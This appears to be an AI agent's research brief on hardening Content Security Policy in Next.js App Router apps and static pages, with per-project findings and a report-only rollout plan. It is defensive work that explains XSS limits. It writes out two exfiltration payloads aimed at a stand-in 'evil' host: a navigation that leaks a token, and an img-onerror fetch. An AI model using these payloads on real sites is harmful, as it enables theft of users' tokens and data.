---
agent: vision
query: Content Security Policy on the Next.js App Router — nonce + strict-dynamic, residual value after output encoding, report-only rollout
date: 2026-09-13
mode: concept
domain: secure-coding
top_finding: `script-src 'self' 'unsafe-inline'` — the policy currently shipping on both PropSignal and Alt. Ego — prevents zero XSS and only bounds egress; and the one gap Ultron flagged (exfiltration by top-level navigation) has no CSP answer at all, because `navigate-to` was removed from CSP Level 3 in Sept 2022 and never shipped in any browser.
applies_to: [alt-ego, auctus, jarvis, general]
connects_to: [2026-06-06-input-validation-vs-output-encoding, 2026-06-05-owasp-top-10-2021-nextjs-supabase, 2026-08-17-nextjs-app-router-authorization-boundaries, 2026-07-14-safe-redirect-validation, 2026-09-12-oauth-scope-token-lifetime-trust-boundary, alt-ego, propsignal-ai, auctus-systems-and-ops, jarvis]
---

# Content Security Policy on the Next.js App Router

## Mode

**concept** — this is a technique Kenneth is deploying across four live surfaces with different constraints, so it needs mechanics + prerequisites + the per-surface migration cost, not a single-question read. It carries dossier weight on two points (the CSP3 meta-delivery rules and Next's nonce-extraction source) because those are where the folklore is wrong.

## Answer

After correct output encoding, CSP still buys you five things encoding cannot: it kills `eval`/`Function`/`setTimeout(string)` DOM-XSS that never passes through an HTML sink at all; it blocks `<base href>` injection (`base-uri`), which has no encoding substitute; it bounds where a *successful* injection can send data (`connect-src`, `img-src`, `form-action`); it closes plugin and framing classes (`object-src`, `frame-ancestors`); and — the real case — encoding must be right at every sink forever, while CSP is right once per document. That asymmetry is why it's worth the work.

But the policy has to actually be strict. `script-src 'self' 'unsafe-inline'` — which is what PropSignal ships today (verified in `next.config.mjs:57`) and what Alt. Ego ships today (`alt-ego-app.html:41`) — permits the exact payload class XSS uses. Ultron's phrasing on 2026-08-17, "CSP prevents no XSS here," is precisely correct, not rhetorical. The upgrade is `script-src 'self' 'nonce-{r}' 'strict-dynamic'`, generated per-request in middleware.

And the one gap Ultron named has no CSP fix. `location = 'https://evil/?t=' + token` is covered by no directive in any shipping browser: `navigate-to` was removed from CSP Level 3 in September 2022 and was never implemented outside dev flags in Chrome and Firefox [7]. `form-action 'none'` covers form submits only; `connect-src` covers fetch/XHR/WS/beacon only. The fix is making the token unreadable to script (HttpOnly cookie) and shortening its TTL — not another directive.

## How it works

**Why allowlists failed, empirically.** Google's internet-scale study (Weichselbaum, Spagnuolo, Lekies, Janc, CCS 2016) measured 1,680,867 hosts and 26,011 unique policies: 94.72% of distinct policies contained exploitable flaws, 75.81% used script allowlists attackers could bypass, and **99.34% of hosts with CSP used policies offering no benefit against XSS**. 14 of the 15 most commonly allowlisted script domains contained unsafe endpoints [3]. `'strict-dynamic'` was the paper's proposed remedy. Cite that number when someone argues for adding a CDN to `script-src` — the empirical answer is that host allowlists don't work.

**`'strict-dynamic'` semantics** [1][4]. Trust given to a script by a nonce or hash propagates to scripts *that script* loads (non-parser-inserted). Critically, its presence makes the browser **ignore** `'self'`, every host allowlist entry, and `'unsafe-inline'` within that directive [4]. That's the security property: you cannot accidentally reopen the policy by adding a domain, and you cannot be bypassed through a same-origin script gadget (a JSONP-ish endpoint or a user-uploaded `.js` under your own origin defeats `'self'` completely). The `'unsafe-inline' https: http:` tail in Google's recommended policy is a CSP2-browser fallback, not a hole — modern browsers discard it once a nonce is present [5].

**What a nonce does not cover.** Nonces apply to inline `<script>` elements. They do **not** apply to inline event handlers — MDN is explicit: "Hashes apply to inline scripts and styles, but not event handlers" [4]. An `onclick=` attribute requires `'unsafe-hashes'` plus a per-handler hash, which is brittle (whitespace changes break it) and also re-enables `javascript:` navigation targets matching a hash [1][4]. The correct fix is `addEventListener`. This is the single largest hidden cost in any CSP migration on a hand-written page, and I measured it below.

**`javascript:` URIs and CSP.** Per CSP3, a `javascript:` navigation is run through the *inline check* against `script-src`, falling back to `default-src` [1]. Consequences, exactly:

| policy | `href="javascript:..."` |
|---|---|
| `script-src 'self' 'unsafe-inline'` | **allowed** — CSP stops nothing |
| `script-src 'self'` | blocked |
| `script-src 'nonce-…' 'strict-dynamic'` | blocked (a nonce cannot be attached to a URI) |
| `script-src 'unsafe-hashes' 'sha256-…'` | allowed if the hash matches |

**Meta-delivered CSP is a crippled CSP** [1]. Spec text: `report-uri`, `frame-ancestors`, and `sandbox` are ignored in a `<meta>` policy, and "The `Content-Security-Policy-Report-Only` header is **not** supported inside a `meta` element." Also: changes to the `content` attribute after parse are ignored. This is load-bearing for Alt. Ego below.

**Next.js nonce plumbing — verified from source, not docs.** `node_modules/next/dist/server/app-render/get-script-nonce-from-header.js`, present identically in wall-street-os's `next@15.5.19` and PropSignal's `next@14.2.35`:

```js
const CSP_NONCE_SOURCE_REGEX = /^'nonce-([A-Za-z0-9+/_-]+={0,2})'$/;
// splits the header on ';', finds the first directive starting with
// 'script-src', else 'default-src', returns the first matching source
```

Three things follow that the docs don't make obvious:

1. **Next reads the nonce from the `Content-Security-Policy` header on the *request*** — not from `x-nonce`. `x-nonce` exists only so *your* code can read it via `headers()`. If you set the CSP on the response but forget `requestHeaders.set('Content-Security-Policy', …)`, Next injects no nonce and every framework script is blocked. This is the #1 way the migration fails.
2. The nonce must match that strict base64 charset. The code comments "Malformed nonces are ignored so the request can continue without a nonce" — so a bad nonce gives you a **silently blocked blank page**, not an error. `Buffer.from(crypto.randomUUID()).toString('base64')` is safe.
3. `(inference, read from source but not executed)` `dir.startsWith('script-src')` is a prefix test with no boundary check, so `script-src-elem` also matches. Declare `script-src` **before** `script-src-elem` or the nonce is pulled from the wrong directive.

**Version facts** [2] (Next docs v16.3.5, updated 2026-03-20): v13.4.20 is the minimum recommended for correct nonce handling and CSP header parsing; v14.0.0 added experimental hash-based SRI. Next 16 renamed `middleware.ts` → `proxy.ts` (export `middleware` → `proxy`, Node runtime only, codemod `npx @next/codemod@canary middleware-to-proxy`) [6]. Both of Kenneth's App Router apps are pre-16, so it's still `middleware.ts`.

**The cost Next states plainly** [2]: nonces force dynamic rendering on every page — static optimization and ISR disabled, PPR incompatible, no CDN caching. The escape hatch that preserves static output is `experimental.sri` (build-time hashes, App Router only, experimental).

## How this applies to Kenneth's stack

### 1. wall-street-os — P2 open since 2026-08-06, and Ultron's recommended fix would break the app

Verified today: `next@15.5.19`, `react@19.0.0`, `next.config.mjs` `headers()` ships five headers and **no CSP**. Also verified: **zero** `dangerouslySetInnerHTML` anywhere in the repo, so the LLM-generated outreach bodies are currently safe on React auto-escaping alone. The risk is the future markdown renderer, exactly as Ultron wrote.

Ultron's on-file recommendation was `default-src 'self'; script-src 'self'; …`. **Do not ship that.** Next's App Router inlines its bootstrap and flight-data scripts (`self.__next_f.push(...)`), which bare `'self'` does not cover — you get a blank page. Two valid paths:

- **Nonce path (ship this).** WSO already has a `middleware.ts`, is an internal deal console, and renders all-dynamic data — so the dynamic-rendering tax is ~zero. Target: `default-src 'self'; script-src 'self' 'nonce-{r}' 'strict-dynamic'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'`. Note two additions Ultron's version omitted and that cost nothing: `base-uri 'none'` (no encoding substitute exists for `<base href>` injection) and `object-src 'none'`. Keep `style-src 'unsafe-inline'` on day one — Tailwind and next/font inject inline styles, and fighting that first is how CSP rollouts get abandoned.
- **No-nonce path.** Next's own documented fallback, `script-src 'self' 'unsafe-inline'` [2]. Closes the ticket on paper, buys egress bounding, prevents no XSS.

**The trap I found reading `middleware.ts`.** It has four early exits: an unauthenticated-mode `return NextResponse.next()` on the *first* branch, a public-paths `return`, a `NextResponse.redirect`, and the final `return`. Header-setting appended at the bottom covers none of them. And the app runs in unauthenticated mode today (no `GOOGLE_CLIENT_ID`/`AZURE_AD_*` set), so a naively-appended CSP would ship on **zero requests** while every smoke test passed — the same false-green shape as `project_false_green_gate_tsbuildinfo`. Restructure: build nonce + CSP string at the top, then apply to whatever response each branch produces. Verify by `curl -I` on a public path *and* a protected path, not just one.

### 2. Alt. Ego — the important one, and it is not a Next.js app

`alt-ego-app.html` is a single 857KB static file with `<meta http-equiv="Content-Security-Policy">`, not a response header. Per les-00004 I re-derived the policy rather than inheriting Ultron's 2026-08-17 read, and **it has moved**: `connect-src` is now `'self'` alone — `api.anthropic.com` and `api.openai.com` are gone, with an in-file comment explaining that a permitted origin nothing legitimately calls is pure exfiltration surface. That is genuinely good work. `script-src 'self' 'unsafe-inline'` is unchanged.

Three spec consequences of meta delivery, all confirmed against CSP3 [1]:

1. **`Content-Security-Policy-Report-Only` does not work in a `<meta>` tag.** The entire rollout path in the next section is unavailable to Alt. Ego until the policy moves to a response header. Since `render.yaml` with `SERVE_STATIC=1` means one service serves both the app and `/api/*`, that's a one-line `res.set()` in Express. **Do this first, before anything else.**
2. `frame-ancestors` is ignored in meta — and the policy doesn't declare it anyway, so clickjacking is governed by whatever `X-Frame-Options` the Render service sets. Verify separately; that's a different finding.
3. Post-parse edits to `content` are ignored.

**The migration cost, measured.** I counted the inline surface in the file: **200 inline event handlers** (176 `onclick=`, 9 `oninput=`, 5 `onchange=`, 2 `onsubmit=`), 6 inline `<script>` blocks (2 `type="module"`), and 2 `<script src>` vendor loads. A nonce fixes the 6 script blocks trivially. It fixes **zero** of the 200 handlers. That is why Ultron sized fix (3) as "L" — the size is the 200, not the 6. `'unsafe-hashes'` + 200 SHA-256s is not a shortcut: it's whitespace-brittle and it re-opens `javascript:` targets.

**Sequencing, by value per hour:**

1. Move CSP from `<meta>` to a response header. Unlocks report-only, `frame-ancestors`, and reporting. XS.
2. `SESSION_TTL_MS` 14d → 24h (`_tokens.js:26`). XS, and worth more than the entire CSP migration.
3. **Accept that the navigation-exfil gap has no CSP answer.** `navigate-to` was removed from the spec in Sept 2022 and shipped nowhere [7]. Ultron's fix (2) — HttpOnly `Secure` `SameSite=Lax` cookie for the same-origin web build, bearer retained only for the Capacitor webview which cannot use cookies — is the *actual* control, because it takes the token out of script reach entirely. CSP is not a substitute here and adding directives that look like they help is worse than admitting the gap.
4. The 200 handlers, as a dedicated frontend pass with event delegation. Until then, Alt. Ego's CSP is an **egress control, not an XSS control** — and with `connect-src 'self'`, `img-src 'self' data:`, `form-action 'none'`, `base-uri 'none'`, `object-src 'none'`, it's a decent one. Just label it correctly.

This chains directly to `2026-09-12-oauth-scope-token-lifetime-trust-boundary`: the 336× window is a *token-lifetime* problem that CSP was never going to solve.

### 3. PropSignal — the finding is already closed, and the CSP was never the fix

Re-derived per les-00004: `web/app/(app)/feed/SignalLedger.tsx` now routes every href through `safeSourceUrl(prov.source_url)`, which parses the URL and checks scheme + host allowlist, returning `null` on a `javascript:` payload. There's a test at `__tests__/signal-provenance.test.ts`. **The 2026-09-08 P1 appears fixed** — confirm with Ultron before closing the ledger entry, since I read the source but did not run the suite.

The CSP lesson stands regardless. PropSignal is `next@14.2.35` / `react@^18.3.1` (18.3.1 resolved on disk), and its CSP at `next.config.mjs:52-70` is a real header with `frame-ancestors 'none'`, `object-src 'none'`, `worker-src 'self' blob:` for MapLibre — good policy, except `script-src 'self' 'unsafe-inline'`. Under that policy a `javascript:` href **executes**. So on 2026-09-08 there were two independent failures stacked: React 18.3.1 only `console.error`s (verified in `node_modules/react-dom/cjs/react-dom.development.js:655` — "A future version of React will block javascript: URLs as a security precaution"), and the CSP permitted it anyway. React 19 turned that into a thrown error [8], which is why the same bug in wall-street-os (React 19.0.0) would have failed loudly.

CSP is a **backstop, not the fix**, here for a specific reason: the same unvalidated URL flows into sinks CSP does not touch — `window.open`, copy-to-clipboard, a server-side `fetch` for enrichment. Validating at the boundary fixes all of them; CSP fixes one. This is `2026-06-06-input-validation-vs-output-encoding` and `2026-07-14-safe-redirect-validation` converging.

PropSignal's next CSP step is cheap: it already has the header infrastructure and is on 14.2.35 (clears the 13.4.20 bar). Move `script-src` to nonce + `strict-dynamic` in `middleware.ts`. The cost is dynamic rendering — for a lead feed reading live Supabase data, that's already the case.

### 4. wow-cockpit — the non-React surface, and it's *easier* than Alt. Ego

Verified at `C:\Users\lionelke\Downloads\JARVIS\bin\wow-cockpit.html`: **no CSP at all** (no header, no meta), 6 `innerHTML` sites, `ig_handle` at `:263` handled as `(l.ig_handle||'').replace(/^@/,'')` with no escaping — while an `esc()` helper exists and *is* used in `fmtInvite` a few lines up. Classic: the escaper exists, one sink doesn't call it. Source is an untrusted web-scraping pipeline.

Counter-intuitive finding: this page has **zero inline `on*=` handlers** — every listener is attached from JS. That makes it *cheaper* to lock down than Alt. Ego, not harder. Move the inline `<script>` blocks to a `.js` file, serve `script-src 'self'`, done.

What CSP buys concretely: the payload that fits an unescaped `href` + text node is `"><img src=x onerror=fetch('https://evil/?c='+…)>`. Under `script-src 'self'` (no `'unsafe-inline'`) the `onerror` never fires. Under `default-src 'self'` the `img src` to an external host is blocked too. So here CSP is genuinely load-bearing. The reason this *class* of surface is harder in general isn't inline handlers — it's that a static file has no framework header layer, so the policy must be attached by whichever process serves `bin/`, and opening the file over `file://` gets no policy at all. Same class as the other JARVIS cockpits (:3037, :3040, :8350) — worth one sweep, not four tickets.

The fix is still `esc(ig)`. CSP is the seatbelt.

## The report-only rollout, concretely

**Stage 0 — where reports go, without standing up infrastructure.** Two zero-third-party options, both compatible with Class A (CLAUDE.md §8):

- **In-repo route handler.** `app/api/csp-report/route.ts` with `export async function POST(req)`. One catch that silently eats reports: violations arrive as `Content-Type: application/csp-report` (legacy `report-uri`) **or** `application/reports+json` (Reporting API `report-to`) — a handler gated on `application/json` drops both. Read `await req.text()` and parse. Route it through the redaction layer from `2026-09-11-structured-logging-redaction-by-construction`; `document-uri` and `blocked-uri` carry query strings, and on Alt. Ego that's how a magic-link token ends up in a violation log.
- **`ReportingObserver` in-page.** No endpoint at all, good for a dev-only sweep. Misses violations that fire before registration.

**Stage 1 — ship three headers at once.** The enforcing and report-only headers coexist; each reports against its own rules and only the enforcing one blocks [9].

```
Reporting-Endpoints: csp-endpoint="/api/csp-report"
Content-Security-Policy: <current permissive policy, unchanged>
Content-Security-Policy-Report-Only: <target strict policy>; report-to csp-endpoint; report-uri /api/csp-report
```

`Content-Security-Policy-Report-Only` **has no effect without a reporting directive** [9] — a report-only header with no `report-to` is a no-op, which is an easy way to spend a week believing you had clean telemetry. Keep the deprecated `report-uri` alongside `report-to`: `report-uri` is deprecated in CSP3 in favor of `report-to` [1] but is still widely honored. `sandbox` is ignored in report-only mode.

**Stage 2 — separate a real block from noise.** Extension injection is the dominant noise source. The tells:

- `blocked-uri` beginning `chrome-extension:`, `moz-extension:`, `safari-extension:` → extension, ignore.
- `source-file` on an extension scheme, or `line-number: 1 / column-number: 1` against a minified bundle → usually injected.
- `blocked-uri: "about"` or `"eval"` with no `source-file` → often browser-internal or a translation/reader feature.
- **The test that settles it:** reproduce in a fresh incognito profile with all extensions disabled. If it doesn't reproduce there, it isn't yours.
- Count **distinct `(effective-directive, blocked-uri, source-file)` tuples**, not raw report volume. One noisy extension emits thousands of identical reports and will make a clean rollout look catastrophic.

**Stage 3 — flip when the distinct-tuple count from clean profiles is zero across a full traffic cycle.** For wall-street-os that means one business week — usage is bursty and low-volume, and a quiet weekend proves nothing. This is the same shape as the pin-check lesson in `project_modellab_capability_layer`: absence of signal is not evidence of health.

**Stage 4 — keep `report-to` on the *enforcing* header permanently**, and put the *next* tightening (dropping `'unsafe-inline'` from `style-src`) in a fresh Report-Only header. An enforcing CSP with no reporting endpoint is a control you cannot tell is broken.

**Alt. Ego cannot do any of this until step 1 of its sequencing** — report-only does not exist in `<meta>` [1].

## How this connects to the wiki

- **Strengthens:** `[[2026-06-06-input-validation-vs-output-encoding]]` — this is the defense-in-depth layer that sits *behind* that brief's thesis; PropSignal's `javascript:` href is the case where encoding was structurally the wrong tool (a URL scheme is not an encoding problem) and CSP was the only remaining net.
- **Strengthens:** `[[2026-09-12-oauth-scope-token-lifetime-trust-boundary]]` — the Alt. Ego navigation-exfil gap is the concrete proof that token lifetime, not browser policy, is the binding control on a script-readable credential.
- **Strengthens:** `[[2026-08-17-nextjs-app-router-authorization-boundaries]]` — same middleware file, same early-return hazard: an authorization branch that returns before the header layer is the shape of both bugs.
- **Strengthens:** `[[2026-06-05-owasp-top-10-2021-nextjs-supabase]]` (A03 Injection) and `[[2026-07-14-safe-redirect-validation]]` — `safeSourceUrl` and safe-redirect validation are the same scheme+host allowlist primitive; worth factoring into one shared util rather than two.
- **Contradicts:** the Ultron 2026-08-06 wall-street-os recommendation `script-src 'self'` — correct in intent, but it would render a blank page on the App Router because Next inlines its own bootstrap. Append a superseding note rather than editing.
- **Contradicts (partially):** Ultron 2026-08-17's reading of Alt. Ego's `connect-src` as `'self' https://api.anthropic.com https://api.openai.com` — as of today's source it is `'self'` alone. The finding was acted on; the ledger entry is stale.
- **New page worth writing:** `[[content-security-policy]]` — there is currently **no** CSP or XSS concept page in `pages/concepts/`, despite four open findings across four surfaces. This is the gap.
- **New page worth writing:** `[[defense-in-depth-vs-primary-control]]` — the recurring reasoning error across all four findings is treating a mitigation as a fix. Same shape as the fail-open CI guard in `project_propsignal_learning_layer`.

## Where we're uncertain

- **`script-src-elem` prefix collision** in Next's nonce extractor: read from source, not executed. Test it before relying on directive ordering.
- **`report-to` browser coverage for CSP specifically**: I did not read a per-browser compat table. The dual `report-to` + `report-uri` recommendation is cheap insurance, not a verified compat claim. `(unverified)`
- **Alt. Ego's 200-handler count is a floor.** Regex over one 857KB file; handlers built as `` on${evt}= `` inside template strings would not be caught. Treat as a lower bound on the migration cost.
- **PropSignal's P1 is closed on my read of the source**, not on a test run. Confirm with Ultron before updating the ledger.
- **Next 16 `proxy.ts`**: the official CSP doc I read is v16.3.5, so its examples use the Next 16 filename and export name. Neither of Kenneth's apps is on 16 — the 14/15 form is identical apart from `middleware.ts` / `export function middleware`.
- **The CCS 2016 figures** come from Google Research's own publication page and the paper abstract, not a full read of the PDF. Triangulated across two independent Google-controlled sources, which is the same organization — a third-party replication would be stronger.
- **`upgrade-insecure-requests`** appears in Next's recommended policy; I did not evaluate whether it interacts badly with Capacitor's `capacitor://localhost` origin for the Alt. Ego native build. Check before adding it there.

## If Kenneth wants to push further

1. **Trusted Types.** `require-trusted-types-for 'script'` is the directive that would have made the wow-cockpit `innerHTML` bug structurally impossible rather than merely mitigated — it turns every DOM XSS sink into a type error at the sink. Chromium-only today, which is the whole question: is a Chromium-only control worth deploying on an internal cockpit where Kenneth controls the browser? That's a real yes/no, not an academic one.
2. **`experimental.sri` vs. nonces for the Auctus portal.** The portal (`portal.auctussystemsops.com`, live, Stripe-connected, client-facing) is the one surface where forcing dynamic rendering on every page has a real performance and hosting cost. Hash-based SRI preserves static generation and CDN caching — but it's experimental, and shipping experimental config under a paying client is its own decision. Worth a dossier on whether the SRI path is stable enough, and what breaks when it isn't.

## Sources

Accessed 2026-09-13.

1. **W3C, Content Security Policy Level 3 (Working Draft).** https://www.w3.org/TR/CSP3/ — normative source for `'strict-dynamic'`, `'unsafe-hashes'`, the meta-delivery exclusions (`report-uri`/`frame-ancestors`/`sandbox` ignored; CSP-Report-Only unsupported in meta), `javascript:` URI inline-check routing, and `report-uri` deprecation. Tier: **primary**.
2. **Next.js, "How to set a Content Security Policy (CSP) for your Next.js application"** (docs v16.3.5, lastUpdated 2026-03-20). https://nextjs.org/docs/app/guides/content-security-policy — the official nonce-in-middleware pattern, the `x-nonce` request header, `headers()` read in a Server Component, the dynamic-rendering/PPR/ISR cost, experimental SRI, and the version table (v13.4.20 minimum for nonce handling; v14.0.0 SRI). Tier: **primary**.
3. **Weichselbaum, Spagnuolo, Lekies, Janc — "CSP Is Dead, Long Live CSP! On the Insecurity of Whitelists and the Future of Content Security Policy," ACM CCS 2016.** https://research.google/pubs/csp-is-dead-long-live-csp-on-the-insecurity-of-whitelists-and-the-future-of-content-security-policy/ — 1,680,867 hosts / 26,011 policies; 94.72% flawed, 75.81% bypassable allowlists, 99.34% of CSP hosts with no XSS benefit; origin of `'strict-dynamic'`. Tier: **primary** (peer-reviewed).
4. **MDN, CSP `script-src` directive.** https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/script-src — `'strict-dynamic'` causing `'self'` / allowlists / `'unsafe-inline'` to be ignored; "Hashes apply to inline scripts and styles, but not event handlers"; `'unsafe-hashes'` scope. Tier: **primary**.
5. **Google, "Strict CSP" (csp.withgoogle.com).** https://csp.withgoogle.com/docs/strict-csp.html — the recommended nonce policy, the `'unsafe-inline' https: http:` backward-compat fallback rationale, and the four deployment steps including refactoring inline handlers and `javascript:` URIs. Tier: **primary** (vendor guidance from the spec authors).
6. **Next.js 16 release notes / upgrade guide — `middleware.ts` → `proxy.ts`.** https://nextjs.org/blog/next-16 and https://nextjs.org/docs/app/guides/upgrading/version-16 — rename, Node-only runtime, `middleware-to-proxy` codemod. Tier: **primary**.
7. **w3c/webappsec-csp issue #608 and mdn/content issue #21114 — `navigate-to` removed from spec.** https://github.com/w3c/webappsec-csp/issues/608 — directive removed Sept 2022, never shipped outside dev flags in Chrome/Firefox. Confirms no CSP control bounds top-level navigation exfiltration. Tier: **primary** (spec issue tracker).
8. **React 19 Upgrade Guide — breaking change "react-dom: Error for javascript URLs in `src` and `href`" (PR #26507).** https://react.dev/blog/2024/04/25/react-19-upgrade-guide — React 19 throws where 18 warned. Tier: **primary**.
9. **MDN, `Content-Security-Policy-Report-Only`.** https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy-Report-Only — coexistence with the enforcing header, the `report-to` requirement ("must be specified, or the header will have no effect"), `Reporting-Endpoints`, `sandbox` ignored in report-only, not supported in `<meta>`. Tier: **primary**.
10. **OWASP Content Security Policy Cheat Sheet.** https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html — "CSP should not be relied upon as the only defensive mechanism against XSS"; recommended nonce/hash policies; report-only-first rollout; the middleware anti-pattern of blanket-stamping nonces onto all script tags. Tier: **primary**.
11. **Source read directly (Kenneth's machine, 2026-09-13):** `wall-street-os/next.config.mjs`, `wall-street-os/middleware.ts`, `wall-street-os/node_modules/next@15.5.19/dist/server/app-render/get-script-nonce-from-header.js`; `Prop-Signal-AI/web/next.config.mjs:40-78`, `web/app/(app)/feed/SignalLedger.tsx:100-158`, `web/node_modules/react-dom@18.3.1/cjs/react-dom.development.js:655`; `Alt.-Ego-/alt-ego-app.html:15-47`; `JARVIS/bin/wow-cockpit.html:248-263`. Tier: **primary**.

### Triangulation notes

- **`'strict-dynamic'` ignores `'self'` and host allowlists**: triangulated across [1] (spec), [4] (MDN, with a worked example), [5] (Google). All three converge; no disagreement.
- **Nonces do not cover inline event handlers**: [1] (`'unsafe-hashes'` exists specifically for event handlers / style attributes / `javascript:` targets) and [4] (explicit MDN statement) converge. [5] independently corroborates by listing "refactor inline event handlers" as a mandatory deployment step rather than a nonce-able case.
- **No CSP directive bounds top-level navigation exfiltration**: [1] (no `navigate-to` in the directive index; only `form-action` and `frame-ancestors` under navigation) and [7] (removal from spec, never shipped) converge. This confirms Ultron's 2026-08-17 observation as a permanent property, not a version gap.
- **Next reads the nonce from the CSP header, not `x-nonce`**: [11] (source) is definitive; [2] (docs, step 2: "Next.js parses the Content-Security-Policy header and extracts the nonce using the `'nonce-{value}'` pattern") agrees. The docs never say *which* CSP header (request vs. response) — the source does, and the distinction is what makes or breaks the deployment.

Save to: JARVIS/wiki/raw/agents/vision/2026-09-13-csp-nonce-strict-dynamic-nextjs-app-router.md — ready to /ingest after save.
